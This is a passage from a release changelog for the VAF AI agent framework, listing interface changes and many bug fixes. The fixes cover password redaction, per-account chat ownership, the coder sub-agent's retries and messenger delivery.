- The Sub-Agent window's lists and objects (files, commits, tasks, sections, sources, drives,
  steps and the rest) now take their fields and value types from one declaration in VAF: the web
  build fails when the window reads a field VAF does not send. The generated
  `web/lib/wsProtocol.ts` carries these shapes for your own UI. The /ws snapshot reports the
  narrower types as a break; no message changes (wire contract `4658b6756fa8`).
- The generated `web/lib/wsProtocol.ts` now says which fields of an object VAF may leave out (a
  room line's `verdict`, a drive's `connected`, a history message's `toolId` and others): they
  are optional there, and every other field of such an object is always present. The /ws snapshot
  records it, and a field that may newly be missing is reported as a break. No message changes
  (wire contract `ef4fd77f7f80`).
- For your own UI: the type and the section titles in the document window's `document_state` are
  always text now and never null. The /ws snapshot reports the narrower types as a break; no
  message changes (wire contract `77bd521586aa`).
- VAF needs about 230 MB less memory, because no separate Node.js server runs for the web
  interface. VAF builds the interface once at its first start after an install or an update and
  shows its loading screen meanwhile.
- `./vaf.sh stop` also frees port 8005, VAF's plain channel while HTTPS is on. On 8001, 8005
  and 8080 its port check stops only VAF's own listener (VAF itself or the llama server):
  another program that holds the port is left running and named, for example "Port 8005 is
  held by another program (PID 4242, node), left running". It also no longer stops a program
  that only mentions `vaf.main` in its command line. Before the port check it still stops,
  by name, every Python process that runs the `vaf.main` module and every process whose
  command line contains `llama-server`, whichever port they hold.
- Settings, the setup wizards, the skill, tool, MCP server and workflow editors and the
  automation form are now named dialogs for screen readers.
- The classic terminal (`vaf run --classic`, and a one-shot `vaf prompt` or `vaf run prompt`
  in a terminal) shows what VAF is doing as status lines only: the animated busy lines during
  tool routing, the intent check, the workflow match and a tool call are gone, and each step
  keeps its line. Voice input there still shows the
  language, the level meter and "Processing...". Creating an automation now also shows an
  "Analyzing automation name" step in the web chat.
- The librarian answers without its pause of about a second for showing its header.
- A research run in its own terminal window now also shows its steps in the chat's Sub-Agent
  window, and the panel in that terminal window lists the same steps.
- In the web UI's research window, a section's word count now grows while it is written, and
  a run that ends early, or whose report could not be saved, says `Stopped`; the chat's
  Sub-Agent window then shows the run as failed instead of completed.
- The coder's terminal panel no longer slows the run down. About a tenth of a second of
  waiting per step and up to a second at the start are gone. The panel shows each reply once
  and no longer shows the model's reasoning, in a terminal window and in the web UI's
  Sub-Agent output. Its first line, "Starting coding agent for: ...", is now inside the panel
  instead of printed above it.
- Library: VAF's Telegram and WhatsApp senders, used by the send tools and by delivery to your
  main messenger, now live in the framework (`vaf.core.telegram_send`, `vaf.core.whatsapp_send`)
  instead of the messenger bridges; the engine imports nothing from VAF's product package. What
  is sent is unchanged.
- A WhatsApp message that a workflow or automation sends outside VAF's server is now checked
  by the running WhatsApp connection itself, whether that chat may be written to, so a refusal
  can take about a second. Problems with the message itself, such as no recipient, are still
  answered at once, and with WhatsApp stopped you are told the connection is not running
  before that check, also for a message sent from VAF's server itself.
- Right after an update, while VAF's server still runs the older version, such a message
  without a named number is refused with the request to restart VAF's server instead of being
  sent unchecked. Messages to a number you name are sent as before.
- The terminal and the service log now also show the status lines the web chat shows.
- The classic terminal's status lines have one look: `| Source  message` in fixed colours,
  with the source in a column of its own, and without the theme bar and the symbols before
  Success, Error, Warning and Info. The line "Response" before a streamed answer now ends
  its own line. A long status line is one line in the service log and in captured output;
  only the terminal wraps it on screen.
- A status line that belongs to no chat or account (for example "Headless agent
  initialized") no longer appears in whichever web chat happens to be open; it shows in the
  terminal and the service log only.
- The debug file `stream_debug_*.txt` is no longer written.
- Library: applications built on VAF hear VAF's status lines (the router, the context, the
  runner's steps) as `new_log` events on `vaf.add_event_listener`; VAF's terminal, its
  terminal app and its web interface are listeners of the same event.
- Library: `save_session()` now also stores the agent's context state (the compressed
  summary and the goal) and the state of your own tools' state providers with the chat;
  switching to another chat starts them fresh and brings each chat's own state back.
- A sub-agent's output and its step descriptions in the Sub-Agent window now hide a
  password you typed in that chat as `[redacted]`, as the chat itself does. The same holds
  for the summary VAF writes when a sub-agent finishes, also while it streams.
- While a reply streams to the Veyllo App, a password you typed in the chat shows as
  `[redacted]`. The finished reply that ends the stream still shows it, as every messenger
  reply does.
- The document editor tool now says the file can open in the web interface while the chat is
  open there and the web interface may read the file, instead of saying it opens.
- The background thinker asks less: after a no or an unanswered question it stops asking
  for a day (longer after repeated no's), asks a get-to-know question at most once a day and
  follows a proposal up only once. Instead it tells you which chats and mails have been
  waiting for an answer for a while, and offers to merge duplicate memories and unify tag
  spellings; it asks you first and changes nothing without your yes (new `memory_tidy`
  tool). Both can be switched off in `config.json` with `thinking_inbox_enabled` and
  `thinking_memory_tidy_enabled`.
- The web UI's Sub-Agent output of a coder running in the background shows the coder's own
  lines, each once, instead of text taken from its drawn panel: no header art, status lines
  or box borders. A burst of lines no longer disappears without a trace: what the output
  skips to keep up, it counts ("[... 25 lines skipped]"). A coder started by VAF's server or
  tray no longer writes its panel into the service log.
- Every answer of VAF's web server that reports a failure (an admin-only action, a missing
  field, something not found, a busy or switched-off service, a failed save) now carries a
  stable `code` beside its text, from the one table of the WebSocket protocol. An `error`
  message names the command it answers (`command`) whenever that command is known; the
  gate's two refusals (an unreadable message, an unknown type) carry none. The web interface looks and behaves the
  same (wire contract `4cf2cf1cd8c9`).
- Five commands that named another account's chat used to be refused without a word: stop, a
  confirmation answer, starting and stopping the interactive browser, and cancelling a
  document's learning. They now answer `access_denied`, and still change nothing in that chat.
- The terminal app attached to the VAF service (`vaf run --attach`) now takes voice input,
  repairs the Docker services, undoes the last snapshot in the folder it was started in,
  exports the chat, lists the tools and shows running sub-agents. `clear` starts a new chat
  there. What it cannot do yet says so, with the way to do it in the browser where there is one.
- Voice input in the terminal app says what is missing when it cannot record (the package and
  its install command, or the microphone) instead of "no speech detected". `/export` names the
  whole path of the file, and says in plain words when the folder does not exist or the path is
  a folder. Questions and menus wrap on a terminal narrower than 64 columns. Typing `@` no
  longer ends the app when the folder it was started in was deleted.

### Fixed

- The text the agent sends with a document on WhatsApp arrives, under the file. Before, only the
  file came, and the agent was told that everything had been sent. A text of more than 1024
  characters comes as a message of its own before the file.
- Voice replies on WhatsApp arrive as voice messages, not as audio files.
- `vaf server ui try` always ends on Ctrl+C. Pressed at the wrong moment, it could hang and had to be
  killed.
- A WhatsApp chat stays one chat when WhatsApp switches from a person's number to an ID that hides
  it: opening it shows the messages of both, and your ten minute pause after answering from the
  agent's phone holds for both.
- A reply no longer runs out of its bubble and under the panel beside the chat. One long line in a
  text box, a wide table or a long path made the whole bubble as wide as itself. Text in a box now
  wraps; code and wide tables scroll inside the bubble.
- A chat keeps its live display while an automation runs: the context figures stay current,
  workflows are found, and DeepSeek Auto no longer switches the chat to the more expensive model.
- The coder survives a dropped connection to the model provider. It waits a few seconds and asks
  again, up to four times, shows that while it waits, and goes on where it was. Before, one failed
  connection ended the run with "VAF Server offline".
- The coder gives up connecting to a provider after 20 seconds and then tries again. Before, one
  try could take five minutes. On a slow connection, raise `api_timeout_connect` in
  `~/.vaf/config.json` while VAF is stopped.
- When the provider stays unreachable or refuses a request, the coder names it, says what you can
  do, and lists the files it has written and the open tasks with the call that continues them.
  Before, only the error came back, and the agent could tell you that nothing had been built.
- A refused certificate, a wrong address, a proxy that blocks the request and a provider that stays
  silent for five minutes are named as what they are. The coder does not try those again.
- `pip install "vaf[server]"` now brings the packages the accounts and the memory need (`sqlalchemy`,
  `asyncpg`, `pgvector`, `numpy`). Without them VAF started and showed its interface, but signing in
  could not work or the Memory page stayed empty.
  Install it again with `pip install -U --pre "vaf[server]"`. Signing in also needs a database, which a
  pip install does not bring: docs/EMBEDDING.md, "Install", has the two ways to get one.
- A chat that cannot be opened is reported at once. The web interface says why, where it showed an
  empty new chat after 15 seconds, and `vaf run` no longer waits 10 seconds. For interfaces of your
  own: `load_session` is answered with an `error` (`not_found` or `failed`) where it was answered
  with nothing.
- When your newest chat cannot be shown, VAF opens the next one instead of an empty page.
- A message into a chat that cannot be opened is refused with the reason, and your text goes back
  into the message box. Before, VAF took it and answered with an internal error.
- A room action that fails unexpectedly says so. Before, it closed the connection of the page.
- A terminal attached to VAF names a chat by its title when it cannot be opened, and says so after a
  reconnect, where it said that VAF was not back yet.
- Opening a chat in the moment its answer is finished shows the answer, its tools and its files
  exactly once. They could appear twice, or not until the next reload, and a finished helper's
  summary was repeated while the next message ran.
- Typing in a long conversation is instant again. Before, the web interface drew the whole
  conversation again for every key and for every update from the agent. In a conversation with many
  tool steps that took longer than the pause between two keys, so the letters fell further behind
  the longer you wrote.
- Word suggestions never hold up typing or anything else, and never show a word for text you have
  already changed.
- The hint in the empty message box and the name of the send button appear in the language of the
  interface.
- The linter works with current versions of ruff again, uses the project's own ruff settings also
  for a single file or a subfolder, and leaves no cache or class files in the project. A correct
  JavaScript file no longer counts as faulty, which kept the coding agent from finishing a task.
- Links that lead in a circle no longer hold up a file tool.
- The librarian's overview counts a linked folder as a folder and no longer counts what is in it.
- The code search finds files in a project that lies below a hidden folder or one named like a
  build folder.
- On a Mac the coder works in the folder or on the file a task names below `/Users` or on another
  disk (`/Volumes`). Before, it did not see such a path and started a new project, or took only
  the end of a path that has a folder named `tmp` or `home` in it.
- The coder takes a path between quotes in a task with the blanks in it, such as
  `"/mnt/My Disk/site/index.html"`. Before, it stopped at the first blank.
- Starting VAF from its icon a second time no longer stops the local model of the VAF that is
  running, which ended the reply it was writing.
- Ctrl+C in the dashboard of `vaf tray` stops the VAF it started again, as the dashboard says. It
  had closed the dashboard only, with the message that it had failed.
- `vaf restart` and `vaf update` over SSH no longer leave a VAF with a window down on Linux. It starts
  without its window and says so.
- When the desktop window fails to start, VAF now goes on without it and opens the browser, instead
  of ending.
- `restart` in a terminal started with a message (`vaf run "do this"`) no longer sends that
  message a second time.
- `vaf run --session` with a chat that does not exist says in the app that it opened a new one.
- A typed API key that the provider rejects is now recognised in the terminal app, `vaf run` and
  `vaf settings`: the provider stays as it was, and VAF says that the key was not accepted. When the
  check fails for another reason (no connection, no credit, an unknown model), VAF switches and
  says which one it was. A correct key is no longer refused because the model's short test answer
  was empty.
- A mistyped API key no longer replaces the one that works. The terminal app, `vaf run` and
  `vaf settings` check a typed key before they store it; when the provider rejects it, the key
  stored before stays, and VAF says so.
- The yes/no questions of the terminal app (`clear`, `undo`, `restart`, `repair`, deleting a chat,
  installing vLLM, a model download) no longer take the Enter that opened them, or a key typed
  before they could be read. A key counts once the question has stood there for about a second;
  until then the row with the keys is dim.
- An API key that a provider repeats in an error message is hidden in the chat, in the coder's
  output and in the logs.
- The terminal app no longer ends when the stored API keys cannot be read; it says so.
- Saving in the browser's Settings no longer brings back a provider that was changed in a
  terminal or another window before Settings was opened.
- A document whose plan the model wrote with an empty or a numeric title no longer shows "null" in
  the document window, breaks that window or ends in an error: the title is written out, or the
  section is called "Section 2" and the document "Document".
- The coding agent no longer starts work in a folder the file tools do not write to, such as
  `/var/www`, where every file it wrote was refused. When you name such a folder it says so;
  started there, it makes a new project folder.
- `undo` in a git project says "git took longer than 60 seconds" when git runs into that limit,
  instead of a part of a command line. When git's `.git/index.lock` stands in the way, it says
  that nothing was restored, where the file is and when to delete it.
- When the web interface cannot reach VAF, the page names `vaf start`, the command that starts VAF
  with its web interface.
- On Windows, an MCP server given as `npx ...` now starts.
- An MCP server that is switched on but not connected says why on its card in Settings and at
  the top of its editor, a remote one too. For a local server the agent hears it as well: its
  program is not on `PATH`, its command names a relative path or starts with a variable. On a
  phone the result of the connection test has a row of its own.
- The confirmation in the browser no longer grows taller than the screen, which on a small phone
  or one held sideways cut off the answers.
- Naming a file as `@path` in a terminal attached to the VAF service no longer puts the whole
  file into the chat: the chat keeps the line you typed, and the agent still reads the file. In
  every terminal the chat's goal keeps the line too, and no longer the file's text.
- The text of a file you attach with `@path` no longer gets into the chat's topics, the last
  request named in the summary of a shortened chat, or a hint in another chat. What you write
  before, between and after the files counts.
- "Always (tool + this folder)" answered in a terminal attached to the VAF service trusts the
  terminal's folder and no longer the one the service runs in. `vaf trust` shows and removes an
  earlier answer.
- The terminal app attached to the VAF service (`vaf run --attach`) always shows the chat it
  receives. After a chat took more than 10 seconds to open, it could show one chat while the
  replies of another arrived, and leave an unused empty chat in the list.
- Spoken answers and VAF's sounds play on Windows when the Windows user name holds an
  apostrophe.
- On Linux a sub-agent's window works when the folder VAF is installed in has a `=` in its name.
- A daily automation or a chat no longer fails because one file of the agent's working memory
  is damaged or written under another key. VAF keeps that file under a new name beside it, says
  so in the log, and goes on with that part empty; the rest of the goal, plan and notes still
  reaches the agent. If the file cannot be renamed, it stays and is not written over. Chats and
  keys that cannot be opened are still reported and left alone.
- Stopping a reply while it is being written no longer shows an API error, and the chat keeps
  your question and the part of the answer you saw. Before, a stop could remove both from the
  stored chat. A stop now shows one notice, also when it is pressed while the model thinks or
  before it wrote anything. The terminal attached to the VAF service keeps a stopped reply in
  one bubble. When you stop the summary of a sub-agent's work, the work's result still arrives.
- A contact is sent nothing from a reply you stopped, also when it was already finished on your
  screen but had not left yet, and nothing once the account lost its access. The chat keeps the
  text for you; the agent, the inbox and its memory no longer take it for sent.
- For applications: `last_turn.stopped` says that a turn was stopped.
- VAF installed in a folder with a space, `&` or a quote in its name starts at login
  once you turn the switch in Settings off and on, and `./vaf.sh stop` finds it there. That
  command also looks at each program's own arguments now before it ends one, so another
  program with a similar path is left alone.
- The document window no longer fails while a section without a title is being written.
- The Telegram and Discord setup windows now show all of their text in the interface
  language, not only the step titles, and their hints name the right step numbers: the
  token step and the invite step are step 3, where the windows and the server's own
  Telegram error said step 2 or step 1. A verification text pasted into the token field is
  now recognised in every language, and the close and copy buttons are named for screen
  readers. The Discord steps follow today's Developer Portal: no "Add Bot" button any more,
  and the install link is set to "None" and saved before the bot is made private. In the dark
  theme the title of that recommendation is readable again.
- The Cloud storage setup window now shows all of its text in the interface language,
  including the sign-in steps, the Nextcloud and iCloud forms, its error messages and the
  time of the last sync, and it no longer promises that files come back from the cloud on
  their own: it says files in the VAF Sync folder are uploaded when you sync the account,
  which is what it does, and that iCloud Drive is used only in that folder. The Nextcloud
  hint gives the menu path in the interface language, the Dropbox form no longer asks for a
  "Client ID", and a refused request no longer puts a browser error text in the banner. A
  sync that failed is now reported instead of passing silently, a sync where only some files
  failed says so and still shows its time, and the next sync or disconnect clears an old
  error. The close, sync and disconnect buttons are named for screen readers, and the
  last-sync time is easier to read.
- The skill and workflow editors now show all of their text in the interface language,
  including field hints, placeholders, error messages and the security-scan override.
  Their close buttons, the remove button of each trigger phrase and the remove button of each
  step are named for screen readers. The note on a shipped skill now says that saving
  replaces the shipped version, and the ID errors say which characters an ID may contain. On
  a phone the footer of both editors grows instead of cutting off the shipped-skill note or
  pushing the save button off the screen, and the workflow editor's Import and Export show
  only their icons there, so the close button stays in view.
- The visibility choice in the skill and custom tool editors, and the custom tool editor
  itself, now show all of their text in the interface language; only the starting code of a
  new tool stays in English. The row that limits a skill or custom tool to administrators
  now reads "Admins only" in both editors, instead of "Only me (admin)" in the skill editor
  and "Admin only" in the tool editor, because it is not tied to the one account that made
  it. The name error says which characters a tool
  name may contain, and the close buttons of the editor and of the user list are named for
  screen readers. In the light theme, the visibility choices in the custom tool editor's side
  panel are now readable.
- The Cloud dashboard now shows all of its text in the interface language, including the
  time of the last sync, file sizes and dates. It also says when a sync failed or only some
  files could be synced, when an account could not be searched (instead of showing "No
  results"), and when an account could not be disconnected, and it says that Sync now
  uploads the VAF Sync folder. The file count of an account appears once it is known instead
  of reading 0, the root folder button names the provider instead of "My Drive", and the
  window no longer shows "no accounts" for a moment while the list loads. Typing a query no
  longer claims "No results" before the search ran: the folder stays in view until you search.
  The close, search and sync buttons are named for screen readers.
- The coder no longer counts a page check (`render_check`) as passed because the page's
  text, title or console output contains the words "Page errors: none"; only the check's
  own line counts. A page whose content cannot be read reliably now says so instead of
  reporting an empty page, and very long console and error lines no longer push the
  screenshot and page text out of the report.
- `vaf run`: the help overlay (F1) fits terminals narrower than 76 columns. It used to cut
  off its right side there. Below 60 columns each command's description now sits under its
  key, and the command list keeps room to read on a 24-row terminal.
- On a phone the Code Viewer keeps the file name readable: its header leaves room for the back
  button of the full-screen view, and the language badge and the button labels fold into icons.
  The custom tool editor puts its Visibility panel under the code instead of beside it, so the
  code uses the full width, and on a phone held sideways the code keeps its room and you scroll
  down to the panel.

- Adding documents to a chat is now checked with the same ownership rule as every other
  chat action. This closes a gap no normal setup could reach: it needed a hand-made
  sign-in token without an account and a hand-edited chat file. The chat files list and
  the image description answer as before, except for a chat file copied or renamed by
  hand so that its name no longer matches the chat inside it: it is now refused, also to
  an admin, because saving it would write into the other chat.
- The Cancel button of the Remove step in the Security overview's known-bad file list showed
  the text `notifications.cancel` instead of a Cancel button label in every language.

- Websites the coder builds from its starter site template no longer load the Inter font
  from Google Fonts: every visitor's browser used to contact Google's font servers, and the
  page looked different without internet. The template now uses the system font of the
  visitor's device and loads nothing from another host. Sites built earlier keep their
  font link until you remove it.
- When documents cannot be kept with a chat, the web interface now gives the true reason:
  the chat's file cannot be read, the chat belongs to another account, or your account cannot
  open it. It used to say the file cannot be read in every case.
- One unreadable entry in the chat store (a broken link, a damaged file) no longer closes the
  web app's connection on connect or leaves the chat list empty. The entry is skipped, left as it
  is and named once in the log (the desktop app's `tray_debug` log, or the terminal for a
  command), and the other chats are listed as before. The same applies to the chat
  history lists of the terminal and to `vaf.list_sessions`.
- An attached Markdown document no longer loads its stylesheet from a public CDN (cdnjs) when it
  opens. The stylesheet now comes with VAF's web interface, so the document is formatted on
  VPN-only and offline installations too, and opening it no longer sends your IP address to a
  third party. It looks exactly as before.
- **`scripts/ci_check.sh` now lists the skipped tests with their reason**, grouped with a count,
  and the browser tests find the Playwright browsers you installed instead of skipping.
- The code editor (Code Viewer, the HTML Viewer's source view and the custom tool editor) now
  comes with VAF's web interface instead of being fetched from a public CDN each time it opens,
  so it works on VPN-only and offline installations. The first open in a browser downloads a few
  MB from your VAF server and says "Loading…" meanwhile; later opens load from the browser's
  cache. If that download breaks off, the editor's place says so and asks for a reload; if only
  the extra part for JavaScript and TypeScript breaks off, the editor still works, and the error
  marks of the file that was open stay missing until the page is reloaded.
- A chat with a very long id (248 to 250 bytes), typically the mail chat of a correspondent
  with a very long email address, is now created on its first message instead of failing
  with "File name too long", archiving or deleting such a chat no longer reports an error
  after it has already been done, and deleting such a chat that is already gone no longer
  asks for a confirmation.
- Settings, the setup windows, the tool, skill, workflow and MCP editors, the automation form
  and the confirmation and picker dialogs now keep keyboard focus inside while they are open,
  move it in when they open and give it back when they close; screen readers treat them as
  modal dialogs again.
- The titles of the Telegram, Discord, Cloud and Calendar setup and of the custom tool, skill
  and workflow editors appear in the interface language.
- The artifact editor says Not saved when an edit could not be saved instead of staying on
  Editing or Saving, and its status words are translated. A save that fails on the server is
  now answered instead of ignored.
- A timer is refused where nothing could run it (the prompt interfaces, `vaf prompt`), instead of
  being set and never firing.
- Resetting the owner's password in Settings changes the password the terminal asks for only once
  the account has it: when the database refused the reset, the terminal used to ask for the new
  password all the same.
- `vaf stop` and `vaf restart` no longer end another program, and `vaf start` and `vaf status` no
  longer take it for VAF, when it runs under the process number VAF had before a crash or a reboot.
- `vaf start` typed in a terminal a sub-agent ran in no longer starts a VAF that takes itself for a
  sub-agent.
- A research report opened in the Document Viewer no longer overwrites a chat that cannot be
  read, and a report for a chat deleted in the meantime is shown without bringing the chat back.
- Attaching a document to a chat whose file cannot be read (for example because its
  encryption key is missing) no longer replaces that chat with an empty one when an
  administrator does it. The documents are not kept, the chat stays as it was, and the web
  interface says why, as it already did for other accounts.
- Pressing Stop when nothing was being answered in that chat (for example while only a helper
  was working, or right after the answer finished) no longer stops your next message at once.
  This holds for the Stop button in the web interface, cancelling in the Veyllo App, and
  `vaf.stop_session` in your own program. A stop during the agent's correction of a reply that
  claimed a helper was running now ends with the usual stop notice. With more than one worker,
  a later worker that starts up no longer releases a chat another worker is answering, so that
  chat's Stop and its one-at-a-time order hold.
- The Whare Wananga lines (a failed tool call re-fed with what was learned about it, a tool
  whose definition changed, a lesson learned from a runtime error) now show in the web chat's
  live step line while the turn runs, as they already did in the terminal. The lesson line goes
  to the chat whose failure taught it; when the lesson is finished only after the reply, the
  web chat does not show it, since the step line ends with the turn. The step line also names
  every speaker as it is (Document Agent, Sub-Agent and the like used to show as System).
- In the web UI, one busy chat no longer silences the step lines of every other chat and
  account: the limit of about three step lines a second now applies per chat, room and
  account instead of across the whole server.
- Starting `vaf run` while VAF runs as a service (`vaf start`, `vaf tray`) no longer marks
  the web chats' running sub-agent tasks as timed out or deletes their results that were not
  delivered yet.
- A coder run now closes its terminal panel when it ends, a run that fails included, so
  VAF's terminal lines come back afterwards. A sub-agent window or a research run that is
  interrupted, Ctrl+C in the window included, now marks its step in the chat's Sub-Agent
  window as failed instead of leaving it running; a window interrupted after its result was
  delivered stays completed. Ctrl+C used to end the window as if the task had finished.
- The coder no longer sends a reply line back to the model twice when the model interrupted
  that line with its reasoning.
- In the web UI's research window, every section after the first stayed on "planned" during
  its whole web search (up to a minute): the step it started with was dropped as too soon
  after the previous section's last update. Every change of a section's step now shows as
  soon as it happens.
- An artifact edit made just before switching to another chat is now saved in the chat it was
  made in. Before, it could overwrite the artifact of the chat switched to, and that chat's
  updates were held back in its editor for a moment.
- An automation whose model is not set up (an API provider that could not be set up, for
  example without a key, or a local model on an installation without local models) is now
  reported as failed, with a note that points to Settings > AI & Model. Before, it ended as
  completed with an empty result.
- **Background work runs once with HTTPS on.** With Local Network and HTTPS on, VAF no
  longer checks the WhatsApp connection and syncs with the cloud twice at the same time, and
  the Veyllo App connection no longer drops when VAF's internal connection (port 8005) fails
  to start or stops on its own. When the main server cannot start because its port is taken,
  the log now says that the Veyllo App connection stopped with it.
- **Account permissions save again.** Turning off "Hands-off for my own account" did
  nothing, and saving a user in the user manager failed with "changed outside VAF" whenever
  the account already had tools, workflows or hands-off set. Both save again, and the switch
  now says when a save fails.
- After you start a new chat and go back to the previous one, VAF remembers that earlier
  conversation again.
- Accounts that are not administrators see their own running sub-agents again, and can stop
  them, including in a long or archived conversation.
- Chats without an owner no longer appear in the chat list of an account that is not the
  machine owner, where they could not be opened.
- `vaf run` and `vaf chat` list your own conversations, without messenger and background
  chats. `vaf session list` still lists every stored session.
- A password you typed in a chat no longer shows in that chat's workflow output, in the
  extracted text of its attached documents or in an edit the agent sends to the Document
  Editor; it shows as `[redacted]` there, and the edit tools tell the agent when an edit shows
  that way. Not covered: a Word, PDF or spreadsheet file the panel draws from the original
  file, the attachment list after a page reload, and a workflow that runs in the background in
  a process of its own, which does not know what you typed. The document stored with the chat
  keeps the text as written.
- After a turn typed in the terminal (`vaf run`, the terminal app), the context bar of the
  web chat shows the real share of the context instead of 0 %, also with an API model. A
  turn in the classic terminal (`vaf run --classic`) no longer moves the context bar in
  every open browser.
- An automation result or a background question in a web chat is now also saved in the chat
  on a slim install (without the web extra), so it is there when you open the chat.
- An automation result or a background question no longer lands in another account's chat,
  whether that chat is open in the admin's browser or is simply the newest one on the machine:
  for an admin it goes to the admin's own chat that was opened last, or else to their newest
  one. An automation result for an account without a web chat of its own gets a new chat,
  named after the automation, which also fixes automation results that were never saved in a
  web chat when there was none.
- An automation can no longer put its question into another account's chat by naming that
  chat: a background question, its reminder and its re-ask go only to a web chat of the
  account itself. A file or document that a workflow, the coder or the librarian writes is
  recorded and shown only in a chat of the account it runs for. A document that a workflow
  started from a chat writes now appears in that chat's workspace, instead of in
  `VAF_Documents`. A background suggestion is
  always saved for the account whose run made it.
- Automatic read-aloud now works in the web interface: with it switched on in Settings,
  each reply is read aloud. It never actually started before. The same repair makes several
  things work that silently did nothing: a first message typed before any chat existed is
  sent; a dictated message is sent on its own, without a click, once you stop speaking, but
  only in the chat where you dictated it (if you switch to another chat or a room in the
  meantime, the text stays unsent in the box of the chat where you dictated it); and the
  settings, MCP servers, automations, notes and to-dos refresh after you save or change
  them.
- With several chat workers (`parallel_main_workers` above 1), a chat's reply, tool cards,
  live views and files no longer show up in another account's browser while an agent room
  turn runs.
- A password typed in the chat that ends in its own first characters no longer
  shows all but its last character for a moment while the reply that repeats it streams.
- A file whose path contains a password typed in the chat is stored with its real path: its
  chip shows the password as `[redacted]` while the answer is written and opens after a
  reload. A browser run that belongs to no chat shows no live view, and never shows one to
  other accounts, also when its room was deleted meanwhile. The live editor of the coding
  agent shows a password typed in the chat as `[redacted]`; the file keeps the real value.
- A new chat now tells the agent its own workspace folder from the first message, even
  before a file was saved there and on a messenger chat's first message, so asking it to list
  its files should no longer show the folder of the chat you used before. A file it writes on
  that first message is saved in the same folder.
- A password or token you type after a word like "password" or "Passwort", or in a known token
  shape, no longer shows up in the context panel, the prompt view, your other open chats or
  tools connected to VAF before the agent has stored it. The agent's reply shows it as
  `[redacted]`, also when it is finished and read aloud; after a reload your chat shows your
  message and the reply as written, until the agent stores the value. A short password made of
  only letters or only digits ("Passwort ist letmein") is not recognised this way. The
  memory-snippets message no longer carries your message text.
- A password or key passed to a tool is now hidden as `[redacted]` also when the model runs
  several tools in one step: the tool card and the logs showed it in clear.
- A tool confirmation of an automation run no longer pops up in the browsers of every
  signed-in account; a run nobody can answer (automation, background thinking, another
  agent's request) now shows no dialog in any browser and is refused at once. With
  several chat workers, a confirmation can no longer reach the account whose room turn
  another worker is running: it goes to its own chat only.
- The terminal app can confirm tools on an install without the server extra; before, every
  confirmation was cancelled.
- The terminal says so when it cannot report to the web interface, and what you will not see
  there. `vaf a2a list` says so when you are in no room.
- For applications built on VAF: every confirmation listener hears a question before its
  answer, also when another listener is interrupted; a wait time too large to be a number
  answers "cancel" instead of raising; and a second question refused in the same chat leaves
  a warning in the log.
- The terminal app (`vaf run`) no longer uses a full CPU core while it waits for you: the
  top bar and the agent's dot redrew the whole conversation up to ten times a second, so the
  load grew with every message. They now redraw only the cells that change. The
  `web_ui_enabled` setting is now described correctly: `vaf run` never starts the web UI by
  itself.
- An automation on a local model whose model server rejects a request is now reported as
  failed ("Der Lauf ist fehlgeschlagen: ...", with the server's reason) instead of as
  "Completed" with an empty result, the same way a failed request to an API provider is.
- `vaf update --dry-run` no longer resets `web/package-lock.json` or `web/next-env.d.ts`;
  it lists that restore as a planned step, and the real update restores them only once it
  is confirmed. When VAF is already up to date, the dry run points to
  `vaf update --dry-run --tag v<version>` to preview a specific release.
- `vaf health` no longer reports the local engine as degraded on an installation with the
  `api` profile: the engine row says that the profile runs no local models.
- `vaf top` shows a service that is still starting, a service that answers while its own
  health check reports unhealthy, or an optional service that needs attention, in yellow
  instead of red, with the same colours as `vaf repair`.
- When the WhatsApp bridge packages cannot be installed or swapped in, the message gives
  the reason ("No space left on device", npm's error code such as `ENOTFOUND`, the timeout,
  or that npm was not found) instead of quoting temporary folders, npm's own paths or its
  cache log; the full error stays in the server log.
- WhatsApp setup no longer stays on "Preparing the WhatsApp bridge" when npm's output is
  not valid UTF-8; the install reports its failure and removes its temporary
  folder.
- A timezone, date format or time format in a user profile that is not text no longer
  makes automations, the calendar or the prompt clock fail; it counts as unset and server
  time is used.
- The first-run wizard's English and German texts no longer use long dashes, and the
  Thai message shown when another save of yours is still running reads naturally.
- Editors and type checkers now know the type of every name `vaf` exports. 31 of them
  (the room names such as `vaf.Room`, the path checks such as `vaf.contained_path`,
  `vaf.VoiceTurnEngine`) were shown as unknown.
- The busy label of an open chat shows its real status, and the terminal spinner no
  longer resets a running chat to idle.
- When the documents of a chat cannot be saved because its file cannot be read, the web
  interface now says so instead of saying nothing, and the message box no longer stays blocked
  as if the documents were still being read in.
- When a chat is stopped while messages still wait in line, every open window of that chat now
  learns it: the web interface and the terminal attached to the VAF service
  (`vaf run --attach`) say that waiting messages were dropped, and no longer keep showing that
  VAF is working. In the browser tab that sent such a message its text goes back into the
  message box when the box is empty, so it is not lost; images sent with it are not put back,
  and the web interface goes on saying so when another waiting message is dropped after it. A
  message the server refuses comes back the same way, and the message box no longer stays
  blocked after it. In a live call the agent says when the task it took on was dropped, if need
  be after a result that is read out first. In the attached terminal, another person's or tab's
  reply that ends first no longer counts as the end of your message.
  A reply that VAF corrects by starting a tool also ends properly now, so the next reply can be
  stopped (wire contract `d67c68dbc0da`).
- A message that VAF drops without an answer (the account lost its access, the chat belongs to
  a messenger, or an unexpected error) now says so in its chat instead of leaving the chat
  waiting. When a reply fails, the chat says so in a plain sentence; the technical text of the
  error is in the log.
- When a chat turn ends with an unexpected error, its details are now always written to
  `crash_<date>.log`, also when VAF was started from the Windows shortcut, where they were lost.
  Passwords and keys in a known form are masked in that file, and one entry holds at most 64,000
  characters.
- Your own Telegram, Discord and WhatsApp chats get a plain sentence for such an error instead
  of its internal text. A model provider's error is still sent as it is.
- A message sent in the web interface while VAF was still finishing the reply before it keeps
  its loading dots and its Stop button until its own reply is done.
- Applications built on VAF: an event listener now hears `turn_left_queue` for every chat turn
  that leaves VAF's task queue, whoever drains it, also for the turns `vaf.stop_session`
  dropped. The new field `dropped` tells the two apart.
- A failed encrypted connection to VAF's own web server no longer ends in an internal error in
  the terminal that wanted to show something there, and no longer ends that terminal's heartbeat.
- Applications built on VAF: a Ctrl+C during `agent.run()` or while using a
  `vaf.ResourceQueue` can no longer leave the queue locked for the application's other threads,
  block a `vaf.ResourceQueue` with a request that was cut off, or keep a slot of it taken. A
  chat whose reply was cut off no longer counts as running, and the turns a Stop drops from the
  queue are announced also when the Stop itself is interrupted. A slot of `queue.lease()` is
  free once nobody has the lease object any more, so keep the object while you need the slot.
- A program that builds several agents with VAF's library ends faster. Each agent looked for other
  VAF processes at the end before it stopped the local model server, half a second and more for
  each one (over two seconds on Windows); the program does it once now.
- A program built on VAF's library prints nothing of VAF's when it ends; it listed the command
  lines of other running programs, with their paths. If its agents use an API provider, it also
  leaves the local model server alone, which it could stop while the model was loading.
